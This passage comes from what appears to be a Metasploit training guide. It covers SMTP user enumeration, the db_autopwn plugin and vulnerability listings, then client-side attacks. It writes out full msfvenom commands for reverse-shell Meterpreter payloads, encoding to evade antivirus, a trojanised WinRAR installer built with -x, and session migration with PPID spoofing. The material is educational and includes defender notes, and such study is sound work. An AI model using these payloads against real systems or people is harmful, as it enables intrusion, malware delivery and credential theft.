- Looking for the schema in the console. Fix: it is written to a file. Use
  `loot` to find the path, then read the file.
- Assuming a hash cannot be cracked because it is "nonreplayable". Fix:
  nonreplayable means you cannot pass it directly. You can still crack it
  offline with John or Hashcat.
- Forgetting that `creds` is per workspace. Fix: check the star before you
  conclude a credential is missing.

**Worked example.** You run `mysql_schemadump` with `root:twinkle`. Then
`loot` gives you a path under `/root/.msf4/loot/`. You read the file and see
the table names and columns, including a `users` table. Then `creds` shows
ten accounts, one with a blank password and nine with hashes. You copy the
hashes into a file and run John with `--format=mysql-sha1`. That is the
whole chain from one credential to the full account list.

**Lab question angle:** "Where does `mysql_schemadump` write its output?"
Answer: into the loot directory under `/root/.msf4/loot/`, as a text file.
"Which command lists stored credentials?" Answer: `creds`.

**Why it works and how defenders stop it:** the schema is readable to any
account with the right privileges, and the user table holds every hash.
Defenders restrict `SELECT` on `mysql.user`, use strong hashing, and remove
accounts that are not needed.

**Memory aid:** Dump to loot, list with `loot`, keys with `creds`.

### 3.26 SMTP Enumeration

**In one line:** SMTP is the mail protocol on port 25, and its auxiliary
modules tell you the mail server version and which user accounts exist.

**Theory in simple words.** The course gives three facts about SMTP:

- SMTP stands for Simple Mail Transfer Protocol and is used to transmit
  email.
- It uses TCP port 25 by default, and can also be configured on TCP 465 and
  587.
- Auxiliary modules can enumerate the SMTP version and the user accounts on
  the target.

Analogy: a post office counter. The clerk will tell you which window
handles which service (the version banner), and if you ask for a name it
will tell you whether that person has a box (the user check).

**How it works:**

1. You connect to port 25 and read the banner. It names the server software
   and version.
2. `VRFY` asks the server whether a mailbox exists.
3. `EXPN` asks the server to expand a mailing list.
4. `RCPT TO` during a mail transaction also reveals whether a recipient is
   valid.
5. Auxiliary modules automate all three checks against a user list.
6. The result is a list of valid addresses, which is a list of usernames.

**Hands-on: the module names.**

The notes give the theory but no SMTP command, so the two module paths
below are added context. They are the standard MSF modules for this job.

```text
msf5 > use auxiliary/scanner/smtp/smtp_version
msf5 > use auxiliary/scanner/smtp/smtp_enum
```

How to read them:

- `smtp_version` connects and prints the banner. It is the safe first step.
- `smtp_enum` takes a `USER_FILE` and tries `VRFY`, `EXPN`, and `RCPT TO`
  for each name.
- Both take `RHOSTS` and `RPORT`. The default `RPORT` is 25.
- The output is not captured in the notes, so no sample is reproduced.

**Useful variations:**

- `set RPORT 587` for a submission port.
- `set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt`
  for a longer list.
- `set THREADS 5` to speed up a large list.

**Common mistakes and fixes:**

- Expecting `VRFY` to work. Fix: most modern servers disable it and return
  `252 Cannot VRFY user`. Use `RCPT TO` instead.
- Scanning port 25 when the server only listens on 587. Fix: try all three
  ports.
- Treating a rejection as proof the user does not exist. Fix: some servers
  reject everything to avoid being an oracle.

**Worked example.** You find port 25 open. You run `smtp_version` and see
an old Postfix banner. You run `smtp_enum` with a user list and get four
valid addresses. Those four names are now candidates for SSH, SMB, and the
web login, because people reuse account names across services.

**Lab question angle:** "Which port does SMTP use by default?" Answer: TCP
25, with 465 and 587 as alternatives. "What can you enumerate over SMTP?"
Answer: the server version and valid user accounts.

**Why it works and how defenders stop it:** the protocol was designed to
tell senders why a message failed, so it answers questions about
recipients. Defenders disable `VRFY` and `EXPN`, use catch-all addresses,
and rate-limit connections.

**Memory aid:** Port 25 tells you the version, `VRFY` tells you the name.

### 3.27 The db_autopwn Plugin

**In one line:** `db_autopwn` is a third-party plugin that takes everything
in the database and runs the matching exploits automatically.

**Theory in simple words.** The plugin was removed from the official
distribution, so you install it by hand. The course shows the GitHub page
and the install steps.

The page describes it as a Metasploit plugin for easy exploit and
vulnerability attack, and states plainly that the `db_autopwn` command was
removed from the official distribution. The install has two routes: clone
the repository, or download the single `db_autopwn.rb` file. Either way the
file ends up in the plugins directory.

Analogy: an automated assembly line. You feed in the inventory and it tries
every tool that might fit each item. Fast, and it makes a lot of noise.

**How it works:**

1. You copy `db_autopwn.rb` into
   `/usr/share/metasploit-framework/plugins/`.
2. You run `load db_autopwn` in the console.
3. `db_autopwn` reads the hosts and services in the current workspace.
4. It matches each service against the exploit modules.
5. It runs the matches, either all of them or a filtered set.
6. `analyze` and `vulns` are the safer alternatives that only report.

**Hands-on: install, load, then analyse instead of firing.**

The install from the capture:

```bash
cd ~/Downloads
ls
sudo mv db_autopwn.rb /usr/share/metasploit-framework/plugins/
```

Sample output:

```text
db_autopwn.rb
```

Then load it:

```text
msf6 > load db_autopwn
[*] Successfully loaded plugin: db_autopwn
msf6 > db_autopwn
```

How to read it:

- `ls` shows the file is in the current directory before you move it.
- `sudo mv` puts it in the plugins directory. The trailing slash on the
  destination means "into this directory".
- `Successfully loaded plugin` is the confirmation. Without it, the file is
  in the wrong place or has a syntax error.
- `db_autopwn` with no arguments prints its usage. The capture shows the
  command but not the usage text.

Then the safer path:

```text
msf6 > analyze
```

Sample output:

```text
[*] Analysis for 10.10.10.4
[*] exploit/windows/smb/ms17_010_eternalblue - ready for testing
[*] exploit/windows/smb/ms17_010_psexec - credentials are required
[*] exploit/windows/smb/smb_doublepulsar_rce - ready for testing
```

How to read it:

- `analyze` checks each host against the exploit modules and reports what
  might work. It does not fire anything.
- `ready for testing` means the module has the information it needs.
- `credentials are required` means the module cannot run without a login.
  That is a to-do, not a failure.
- Three modules for one host is normal. MS17-010 has several implementations.

**Useful variations:**

- `db_autopwn -p -t -e` runs every matching exploit. Loud and risky.
- `db_autopwn -p 445` limits to port 445.
- `analyze -a` analyses every host in the workspace.
- `vulns` lists what the analysis found.

**Common mistakes and fixes:**

- Running `db_autopwn` with no filter on a live network. Fix: it will fire
  every match and may crash services. Use `analyze` first.
- Loading the plugin from the wrong directory. Fix: the file must be in
  `/usr/share/metasploit-framework/plugins/`, not in your home directory.
- Expecting the plugin to survive an update. Fix: a package update can
  remove it. Keep a copy.

**Worked example.** You import a scan of 10.10.10.4, load the plugin, and
run `analyze`. It reports EternalBlue as ready and psexec as needing
credentials. You run the EternalBlue module by hand, with a payload you
chose, instead of letting `db_autopwn` fire everything. That is the
professional use: the plugin for the shortlist, your judgement for the
trigger.

**Lab question angle:** "Why is `db_autopwn` not available by default?"
Answer: the command was removed from the official distribution, so it must
be installed as a plugin. "What does `analyze` do?" Answer: it checks hosts
against exploit modules and reports which are ready, without running them.

**Why it works and how defenders stop it:** automated exploitation is loud.
Every module fires in sequence, which produces a burst of exploit traffic
that any IDS will flag. Defenders benefit from the noise, and that is the
main reason to prefer `analyze`.

**Memory aid:** Plugin in, `load` it, `analyze` before you fire.

### 3.28 analyze, vulns, and Reading a Vulnerability Row

**In one line:** `vulns` lists what the scanners found, and `vulns -p 445`
narrows it to one port.

**Theory in simple words.** Every module that detects something writes a
vulnerability row. `vulns` prints those rows with a timestamp, a host, and
a name. The name is often long because it lists every alias for the same
flaw.

The capture on page 19 shows two rows for 10.10.10.4: the MS17-010 check
and an SMB signing finding.

Analogy: a medical chart. Each entry has a date, a patient, and a
diagnosis. The diagnosis line can be long because it lists every name the
condition has been published under.

**How it works:**

1. A module detects a condition and writes a row.
2. The row records the time, the host, and the finding name.
3. `vulns` prints every row in the workspace.
4. `vulns -p 445` filters to findings from port 445.
5. The `References` block below the table lists the CVEs, vendor bulletins,
   and exploit IDs for the finding.
6. `analyze` uses the same data to suggest exploit modules.

**Hands-on: filter the vulnerability list by port.**

```text
msf6 > vulns -p 445
```

Sample output:

```text
Vulnerabilities

Timestamp                 Host        Name
2021-11-15 00:52:13 UTC   10.10.10.4  MS17-010 (alias list below)
2021-11-15 00:52:13 UTC   10.10.10.4  SMB Signing not required
```

The first row's full name, as printed, is:

```text
MS17-010: Security Update for Microsoft Windows SMB Server (4013389)
(ETERNALBLUE) (ETERNALCHAMPION) (ETERNALROMANCE) (ETERNALSYNERGY)
(WannaCry) (EternalRocks) (Petya) (uncredentialed check)
```

The aliases are all one name, not separate findings.

How to read it:

- Both rows share a timestamp, so one scan produced both.
- The long name is one finding with many aliases. `MS17-010` is the vendor
  bulletin. `4013389` is the knowledge base number. The names in capitals
  are the exploit families that use it: EternalBlue, EternalChampion,
  EternalRomance, EternalSynergy, WannaCry, EternalRocks, Petya.
- `(uncredentialed check)` means the module confirmed the flaw without a
  login. That is a strong result.
- `SMB Signing not required` is a separate finding. It is not a remote code
  execution flaw, but it enables relay attacks, which is the module 4.2
  material.
- The `References` block below the table lists the CVEs (2017-0143 to
  2017-0148), the vendor bulletins, and the exploit database IDs. The
  capture prints them on one very long line, so they are summarised here
  rather than reproduced.

**Useful variations:**

- `vulns` with no filter shows everything in the workspace.
- `vulns -p 445 -s name` sorts by name.
- `vulns -h` lists the filters.
- `analyze` after `vulns` to see which modules match.

**Common mistakes and fixes:**

- Reading the long name as several findings. Fix: one row is one finding.
  The aliases are in the name.
- Assuming a vulnerability row means the exploit will work. Fix: the check
  confirms the flaw exists. The exploit still has to succeed, and that
  depends on the payload and the target.
- Forgetting the timestamp. Fix: it tells you which scan produced the row,
  which matters when you rescan after a change.

**Worked example.** You run an SMB scan against 10.10.10.4. `vulns -p 445`
shows MS17-010 and SMB signing not required. You run `analyze` and it lists
EternalBlue as ready. You load the module, set the payload, and run it. The
vulnerability row was the evidence that justified the exploit.

**Lab question angle:** "Which command lists detected vulnerabilities?"
Answer: `vulns`. "What does `(uncredentialed check)` mean?" Answer: the
module confirmed the flaw without authenticating.

**Why it works and how defenders stop it:** the checks are the same probes
a scanner uses, so they are detectable and they only work on unpatched
systems. Patching MS17-010 and requiring SMB signing removes both rows.

**Memory aid:** `vulns` is the chart, `-p` is the page for one port.

### 3.29 Client-Side Attacks

**In one line:** a client-side attack makes the victim run your payload, so
you exploit a person rather than a service.

**Theory in simple words.** The course gives four points:

- A client-side attack coerces a client into executing a malicious payload
  that connects back to the attacker.
- It typically uses social engineering, such as a malicious document or a
  portable executable.
- It exploits human vulnerabilities rather than vulnerabilities in services
  or software on the target.
- Because the payload is transferred and stored on the client's disk,
  attackers must be aware of antivirus detection.

Analogy: a service exploit is picking the lock on the front door. A
client-side attack is handing someone a parcel and asking them to open it.

**How it works:**

1. You build a payload file: an executable, a document, or a script.
2. You deliver it: email attachment, download link, USB, or a chat message.
3. The user opens it.
4. The payload runs and calls back to your handler.
5. You get a session as that user.
6. The whole chain depends on the user clicking, which is why it is called
   client-side.

**Hands-on: the two tools involved.**

The notes introduce the concept here and the tools on the next pages. The
two commands below are the shape of the workflow; the full detail is in
blocks 3.30 to 3.34.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -f exe > payload.exe
```

How to read it:

- `msfvenom` builds the file. Covered in block 3.30.
- `-p` selects the payload.
- `LHOST` and `LPORT` are where the payload calls back.
- `-f exe` sets the output format.
- `> payload.exe` writes the binary to a file.

Then the listener:

```text
msf6 > use multi/handler
```

Covered in block 3.31.

**Useful variations:**

- A document payload instead of an executable, which is more likely to be
  opened.
- A payload embedded in a legitimate installer with `-x`. Covered in block
  3.33.
- A payload delivered by a link rather than an attachment.

**Common mistakes and fixes:**

- Sending an unsigned executable by email. Fix: mail filters block it. Use a
  document, a link, or a signed installer.
- Forgetting the listener. Fix: the payload calls back to nothing and the
  user sees a crash. Start the handler first.
- Assuming the payload will survive antivirus. Fix: it usually will not
  without encoding, and often not even then.

**Worked example.** You build `payload.exe` with `msfvenom`, start
`multi/handler`, and deliver the file. The user runs it. The handler prints
`Sending stage` and a session opens as that user. You never touched a
service. The vulnerability you exploited was the user's decision to run an
unknown file.

**Lab question angle:** "What is a client-side attack?" Answer: an attack
that coerces a client into executing a malicious payload that connects back
to the attacker. "Why does antivirus matter more here?" Answer: the payload
is written to disk on the client, where file scanning can see it.

**Why it works and how defenders stop it:** the payload has to cross the
perimeter and land on disk, which gives defenders several chances to stop
it: mail filtering, attachment sandboxing, application allow-listing,
mark-of-the-web warnings, and user training.

**Memory aid:** Server-side picks the lock, client-side asks for the key.

### 3.30 msfvenom: Generating Payloads

**In one line:** `msfvenom` builds a standalone payload file in any format
you need, and it is the tool that turns a payload name into something you
can deliver.

**Theory in simple words.** The course defines msfvenom as a command line
utility that generates and encodes MSF payloads for various operating
systems and web servers. It is a combination of two older utilities,
`msfpayload` and `msfencode`. You use it to build a malicious Meterpreter
payload that can be transferred to a client, which then connects back to
your handler.

Analogy: a key-cutting machine. You choose the blank (the format), the
pattern (the payload), and the address it should fit (LHOST and LPORT). The
machine cuts a key you can hand to someone.

**How it works:**

1. You choose a payload with `-p`.
2. You set `LHOST` and `LPORT` as payload options.
3. You choose an architecture with `-a` if the default is wrong.
4. You choose an output format with `-f`.
5. You redirect the binary output to a file.
6. msfvenom prints the payload size and the final file size.

**Hands-on: build a 32-bit and a 64-bit Windows executable.**

```bash
msfvenom -a x86 -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.10.5 LPORT=1234 -f exe > payloadx86.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of exe file: 73802 bytes
```

Then the 64-bit version:

```bash
msfvenom -a x64 -p windows/x64/meterpreter/reverse_tcp \
  LHOST=10.10.10.5 LPORT=1234 -f exe > payloadx64.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of exe file: 7168 bytes
```

How to read it:

- `[-] No platform was selected` is a warning, not an error. msfvenom read
  the platform from the payload name and carried on.
- `No encoder specified, outputting raw payload` tells you the payload is
  unencoded. That matters for antivirus.
- `Payload size: 354 bytes` is the shellcode. `Final size of exe file:
  73802 bytes` is the whole file, including the executable template.
- The x86 file is 73802 bytes and the x64 file is 7168 bytes. The difference
  is the template, not the payload. The x86 template is much larger.
- The x64 payload is larger (510 vs 354) because 64-bit addresses take more
  bytes.

Then a Linux ELF:

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -f elf > ~/Desktop/Linux_Payloads/payloadx86
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Linux
from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 123 bytes
Final size of elf file: 207 bytes
```

How to read it:

- No `-a` this time, so msfvenom selected `x86` from the payload name. The
  `[-]` line tells you it did.
- `Payload size: 123 bytes` and `Final size of elf file: 207 bytes` are much
  smaller than the Windows sizes. An ELF has far less overhead than a
  Windows PE.

**Useful variations:**

- `msfvenom --list formats` prints every output format. The capture shows
  the command but not the list.
- `-f psh` for a PowerShell script, `-f raw` for shellcode, `-f elf` for
  Linux.
- `-f asp`, `-f jsp`, `-f war` for web shells.
- `-o payload.exe` instead of `>` to write the file. Both work.

**Common mistakes and fixes:**

- Forgetting `LHOST`. Fix: the payload has no callback address and never
  connects. Always set it.
- Using `127.0.0.1` as `LHOST`. Fix: use the address the target can reach.
- Building a 64-bit payload for a 32-bit target. Fix: check the target
  architecture first. A 32-bit payload works on both, a 64-bit payload only
  on 64-bit.
- Wondering why the file is huge. Fix: the template dominates the size. Use
  `-x` with a small template if size matters.

**Worked example.** You need a payload for a Windows 7 x64 host. You build
the x86 version because it runs on both architectures, note the 73802-byte
size, and start a handler with the same payload name, `LHOST`, and `LPORT`.
The size tells you what to expect on the wire when the file transfers.

**Lab question angle:** "What two tools did msfvenom replace?" Answer:
`msfpayload` and `msfencode`. "Which flag sets the output format?" Answer:
`-f`.

**Why it works and how defenders stop it:** the file has to be written to
disk and executed, so file scanning, application control, and user
awareness all apply. An unencoded payload is caught by signature. Encoding
helps against old signatures and rarely against modern behaviour analysis.

**Memory aid:** `-p` payload, `-a` arch, `-f` format, `LHOST` and `LPORT`
where to call.

### 3.31 The multi/handler Listener

**In one line:** `multi/handler` is the listener that catches a reverse
payload, and it must match the payload you generated exactly.

**Theory in simple words.** A reverse payload calls back to you. Something
has to be listening. `multi/handler` is that listener. It is an exploit
module with no exploit: it just waits, accepts the connection, and hands
over the session.

The course shows the first two commands on page 20. The default payload is
`generic/shell_reverse_tcp`, and you change it to the one you generated.

Analogy: a fishing net. The payload is the fish that swims toward you. The
handler is the net you put in the water. A net with the wrong mesh size
does not catch your fish.

**How it works:**

1. You load `multi/handler`.
2. You set `PAYLOAD` to the exact payload name you used in msfvenom.
3. You set `LHOST` to your address and `LPORT` to your port.
4. You run it. It prints `Started reverse TCP handler`.
5. The target executes the payload and connects.
6. The handler sends the stage and opens a session.

**Hands-on: load the handler and set the payload.**

```text
msf6 > use multi/handler
```

Sample output:

```text
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
```

How to read it:

- `Using configured payload generic/shell_reverse_tcp` is the default. It is
  a plain shell, not Meterpreter, so you must change it.
- `set payload` is lowercase here. MSF option names are case-insensitive,
  so `set PAYLOAD` works the same way.
- `payload => windows/meterpreter/reverse_tcp` echoes the new value. That
  echo is your confirmation.
- The prompt stays `exploit(multi/handler)` because the handler is an
  exploit module.

**Useful variations:**

- `set ExitOnSession false` to keep listening after the first session.
- `set LHOST 0.0.0.0` to listen on every interface.
- `exploit -j` to run the handler as a background job.
- `sessions -l` to list sessions and `sessions -i 1` to enter one.

**Common mistakes and fixes:**

- A payload name that does not match msfvenom. Fix: copy the exact string.
  `windows/meterpreter/reverse_tcp` and
  `windows/x64/meterpreter/reverse_tcp` are different payloads.
- `LHOST` set to `127.0.0.1`. Fix: use the address the target can reach.
- Starting the handler after the payload runs. Fix: start the handler first,
  or the callback is refused and the payload exits.

**Worked example.** You generate `payloadx86.exe` with
`windows/meterpreter/reverse_tcp`, `LHOST=10.10.10.5`, `LPORT=1234`. You
load `multi/handler`, set the same three values, and run. The handler prints
`Started reverse TCP handler on 10.10.10.5:1234`. You deliver the file, the
user runs it, and the session opens. Three matching values, one session.

**Lab question angle:** "What is `multi/handler`?" Answer: a listener
module that catches a reverse payload and opens a session. "What must match
between msfvenom and the handler?" Answer: the payload name, `LHOST`, and
`LPORT`.

**Why it works and how defenders stop it:** the callback is an outbound
connection from the victim to an unknown address. Defenders block it with
egress filtering and flag it with network monitoring. That is why attackers
prefer common ports and allowed destinations.

**Memory aid:** Same payload, same host, same port, or no session.

### 3.32 Encoding Payloads with msfvenom

**In one line:** encoding rewrites the payload's bytes so its signature
changes, which defeats old antivirus and nothing more.

**Theory in simple words.** The course makes four points:

- The payload is stored on the client's disk, so antivirus detection
  matters.
- Most end-user antivirus uses signature-based detection.
- Encoding can evade older signature-based antivirus.
- Encoding modifies the payload shellcode with the objective of modifying
  the payload signature.

That last phrase is precise. Encoding changes the signature. It does not
change what the payload does.

Analogy: repainting a car. The shape is the same, the plate is the same,
but the colour is different. A guard looking for a red car misses it. A
guard checking the plate does not.

**How it works:**

1. You add `-e <encoder>` to the msfvenom command.
2. msfvenom encodes the payload once by default.
3. `-i <n>` runs the encoder n times, each pass on the previous output.
4. Each pass grows the payload, because the decoder stub is added each time.
5. The output file contains the encoded payload plus a decoder that reverses
   it at run time.
6. The decoder is itself a signature, which is why modern antivirus still
   catches encoded payloads.

**Hands-on: list the encoders, then encode once and ten times.**

```bash
msfvenom --list encoders
```

Sample output:

```text
Framework Encoders [--encoder <value>]

    Name                    Rank       Description
    ----                    ----       -----------
    cmd/brace               low        Bash Brace Expansion Command Encoder
    cmd/echo                good       Echo Command Encoder
    cmd/generic_sh          manual     Generic Shell Variable Substitution
    cmd/ifs                 low        Bourne IFS Substitution
    cmd/perl                normal     Perl Command Encoder
    cmd/powershell_base64   excellent  Powershell Base64 Command Encoder
    cmd/printf_php_mq       manual     printf(1) via PHP magic_quotes
    generic/eicar           manual     The EICAR Encoder
    generic/none            normal     The "none" Encoder
```

Then encode once:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -e x86/shikata_ga_nai -f exe > encodedx86.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai chosen with final size 381
Payload size: 381 bytes
Final size of exe file: 73802 bytes
```

Then ten times:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -i 10 -e x86/shikata_ga_nai -f exe > encodedx86.exe
```

How to read it:

- `Found 1 compatible encoders` means only one encoder fits this payload and
  architecture. That is normal for `x86/shikata_ga_nai`.
- `succeeded with size 381 (iteration=0)` is the first pass. The size grew
  from 354 to 381, which is the decoder stub.
- `Final size of exe file: 73802 bytes` is unchanged from the unencoded
  build. The executable template dominates the size, so the payload growth
  is invisible at file level.
- `-i 10` runs ten passes. The capture on page 22 shows the sizes climbing
  by 27 bytes per pass: 381, 408, 435, and so on.
- The `cmd/*` encoders are for command injection, not for executables. They
  encode a command string, not shellcode.

**Useful variations:**

- `-i 5` for a middle ground between size and signature change.
- `-e x86/shikata_ga_nai -i 10 -b '\x00'` to avoid null bytes.
- `--list encoders` with `grep x86` to see only the x86 encoders.
- `-e generic/none` to explicitly disable encoding.

**Common mistakes and fixes:**

- Thinking ten passes makes the payload undetectable. Fix: it makes it
  larger. Modern antivirus detects the decoder stub, not the payload.
- Encoding a payload for the wrong architecture. Fix: `x86/shikata_ga_nai`
  is for x86. A 64-bit payload needs a 64-bit encoder or none.
- Expecting the file size to grow with `-i 10` in an exe. Fix: the template
  hides the growth. Check `Payload size`, not the file size.

**Worked example.** You build the payload unencoded and get 354 bytes of
shellcode. You rebuild with `-e x86/shikata_ga_nai` and get 381. You rebuild
with `-i 10` and the passes climb to 624 bytes. The file size stays at
73802 bytes because the template is fixed. You now know exactly what
encoding costs and what it buys.

**Lab question angle:** "What does encoding change?" Answer: the payload
signature, not the behaviour. "Which encoder does the course name for
Windows payloads?" Answer: `x86/shikata_ga_nai`.

**Why it works and how defenders stop it:** encoding defeats a hash or byte
signature. It does not defeat behaviour analysis, emulation, or memory
scanning. Modern endpoint tools run the file in a sandbox and watch what it
does, which is why encoding alone is no longer enough.

**Memory aid:** Encoding repaints the car, it does not change the plate.

### 3.33 Embedding a Payload in a Template with -x

**In one line:** `-x` takes a legitimate executable and injects your payload
into it, so the file looks like the program the user expects.

**Theory in simple words.** A bare Meterpreter executable is suspicious. A
WinRAR installer that also opens a session is not. `-x` lets you use a real
program as the template, and msfvenom adds your payload to it.

The capture on page 22 uses `wrar602.exe`, the WinRAR 6.02 installer, as the
template. The output file is named `winrar.exe`.

Analogy: putting your letter inside a real envelope with a real logo. The
recipient sees the logo and opens it.

**How it works:**

1. You download a legitimate installer.
2. You add `-x <template>` to the msfvenom command.
3. msfvenom encodes the payload and injects it into the template.
4. The output is a working installer that also runs the payload.
5. The file size becomes the template size plus the payload.
6. The user runs it, the installer opens, and the payload calls back.

**Hands-on: build a trojanised installer.**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 \
  LPORT=1234 -e x86/shikata_ga_nai -i 10 -f exe \
  -x ~/Downloads/wrar602.exe > ~/Desktop/Windows_Payloads/winrar.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 1 compatible encoders
Attempting to encode payload with 10 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai succeeded with size 408 (iteration=1)
x86/shikata_ga_nai succeeded with size 435 (iteration=2)
x86/shikata_ga_nai succeeded with size 462 (iteration=3)
x86/shikata_ga_nai succeeded with size 489 (iteration=4)
x86/shikata_ga_nai succeeded with size 516 (iteration=5)
x86/shikata_ga_nai succeeded with size 543 (iteration=6)
x86/shikata_ga_nai succeeded with size 570 (iteration=7)
x86/shikata_ga_nai succeeded with size 597 (iteration=8)
x86/shikata_ga_nai succeeded with size 624 (iteration=9)
x86/shikata_ga_nai chosen with final size 624
Payload size: 624 bytes
Final size of exe file: 3104896 bytes
```

How to read it:

- Ten `succeeded` lines, one per pass. The size grows by exactly 27 bytes
  each time, which is the decoder stub added per pass.
- `chosen with final size 624` is the payload after all ten passes.
- `Final size of exe file: 3104896 bytes` is about 3 MB. That is the WinRAR
  installer plus the payload. A 3 MB installer is plausible, which is the
  point.
- The output path is absolute, so the file lands in
  `~/Desktop/Windows_Payloads/` regardless of the current directory.

The capture then lists the directory:

```text
kali@kali:~/Desktop/Windows_Payloads$ ls
encodedx86.exe  payloadx64.exe  payloadx86.exe
```

`winrar.exe` is not in that listing. The next page shows it present, so the
listing was probably taken before the write finished. It is flagged in
section 9 rather than silently corrected.

**Useful variations:**

- `-k` keeps the original program's behaviour and runs the payload as a
  separate thread. Without `-k`, the payload runs and the original program
  may not.
- `-x` with a small installer produces a smaller output file.
- `-f exe-service` for a payload that installs as a service.

**Common mistakes and fixes:**

- Forgetting `-k`. Fix: without it the template may not run, and the user
  sees nothing. `-k` keeps the program working.
- Using a template that is already flagged. Fix: pick a clean, current
  installer.
- Assuming the file will pass antivirus. Fix: a trojanised installer is one
  of the most detected patterns. Expect it to be caught.

**Worked example.** You download the WinRAR installer, build `winrar.exe`
with `-x` and `-i 10`, and get a 3 MB file. You start the handler and send
the file. The user runs it, WinRAR opens, and the handler prints `Sending
stage`. The user saw an installer. You got a session.

**Lab question angle:** "What does `-x` do?" Answer: it uses the given
executable as a template and injects the payload into it. "What does `-k`
add?" Answer: it keeps the original program's behaviour alongside the
payload.

**Why it works and how defenders stop it:** the file is a real program with
a real signature, so a name-based check passes. Defenders use hash
reputation, digital signature validation, sandbox detonation, and
application control. A trojanised installer usually fails at least one of
those.

**Memory aid:** `-x` is the envelope, `-k` keeps the letter inside readable.

### 3.34 Running the Handler, sysinfo, and migrate

**In one line:** `run` starts the listener, `sysinfo` tells you what you
landed on, and `migrate` moves the session into a safer process.

**Theory in simple words.** This block is the payoff of blocks 3.30 to
3.33. The payload was built, delivered, and executed. The handler catches
it, and then you do three things in order: confirm the target, check your
privilege, and move to a stable process.

The capture on page 22 shows all three, plus a warning that is worth
understanding.

Analogy: you have climbed in through a window. `sysinfo` looks around the
room. `migrate` moves you from a folding chair to a fixed seat so nobody
notices when the chair is taken away.

**How it works:**

1. `run` starts the handler and prints the listening address.
2. The target connects and the handler sends the stage.
3. A session opens with a number and a socket pair.
4. `sysinfo` reports the host, OS, architecture, and payload.
5. `migrate` moves the session into another process.
6. The session survives the original process closing.

**Hands-on: catch the session and migrate.**

```text
msf6 exploit(multi/handler) > run
```

Sample output:

```text
[*] Started reverse TCP handler on 10.10.10.5:1234
[*] Sending stage (175174 bytes) to 10.10.10.7
[*] Meterpreter session 1 opened (10.10.10.5:1234 -> 10.10.10.7:49225)
at 2021-11-20 19:24:02 -0500

meterpreter > sysinfo
```

```text
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 5
Meterpreter     : x86/windows
```

Then migrate:

```text
meterpreter > run post/windows/manage/migrate
```

Sample output:

```text
[!] SESSION may not be compatible with this module:
[!]  * missing Meterpreter features: stdapi_sys_process_set_term_size
[*] Running module against WIN7-PC
[*] Current server process: winrar.exe (2944)
[*] Spawning notepad.exe process to migrate into
[*] Spoofing PPID 0
[*] Migrating into 1720

[+] Successfully migrated into process 1720
```

How to read it:

- `Started reverse TCP handler on 10.10.10.5:1234` confirms the listener.
- `Sending stage (175174 bytes) to 10.10.10.7` is the staged payload
  transferring. The target is 10.10.10.7.
- `Meterpreter session 1 opened` gives the session number. `->` separates
  your socket from the target's socket.
- `Meterpreter : x86/windows` with `Architecture : x64` means a 32-bit
  payload on a 64-bit system. That is why the migrate module warns about a
  missing feature: the 32-bit Meterpreter lacks some 64-bit calls.
- `Current server process: winrar.exe (2944)` shows the session is running
  inside the trojanised installer. If the user closes WinRAR, the session
  dies.
- `Spawning notepad.exe process to migrate into` and `Migrating into 1720`
  show the move. `Spoofing PPID 0` hides the parent process.
- `Successfully migrated into process 1720` is the confirmation. The
  session now lives in notepad, which stays open.

**Useful variations:**

- `migrate 1720` directly, if you already know the PID from `ps`.
- `run post/windows/manage/migrate` is the module form. `migrate` alone is
  the built-in command.
- `getuid` before and after migrating. The user does not change, but the
  process does.
- `ps` to list processes and pick a long-lived one.

**Common mistakes and fixes:**

- Migrating into a process that belongs to another user without the right
  privilege. Fix: migrate into a process your user owns, or get SYSTEM
  first.
- Migrating into a short-lived process. Fix: pick `explorer.exe` or another
  process that runs for the whole session.
- Ignoring the `[!]` warnings. Fix: read them. The missing feature warning
  explains why some post modules will fail on a 32-bit payload.

**Worked example.** You run the handler, the session opens, and `sysinfo`
shows Windows 7 x64 with an x86 Meterpreter. You run `ps` and see the
session is inside `winrar.exe`. You migrate to `notepad.exe` and the session
survives the user closing WinRAR. Then you run `getsystem` and `hashdump`.

**Lab question angle:** "Why migrate?" Answer: so the session survives the
process that launched the payload closing. "What does `Sending stage`
prove?" Answer: the payload is staged and the stage is being transferred.

**Why it works and how defenders stop it:** migration is process injection,
which is a behaviour, not a file. Defenders detect it with endpoint tools
that watch for cross-process writes and unusual parent-child relationships.
`Spoofing PPID 0` is specifically designed to defeat parent-process checks.

**Memory aid:** Run, sysinfo, migrate, then work.

### 3.35 Resource Scripts

**In one line:** a resource script is a text file of console commands that
runs in order, so you stop retyping the same six lines.

**Theory in simple words.** The course describes resource scripts as a
feature that automates repetitive tasks and commands. They work like batch
scripts: you list msfconsole commands and they execute sequentially. You
load the script with msfconsole and it runs the commands for you. Typical
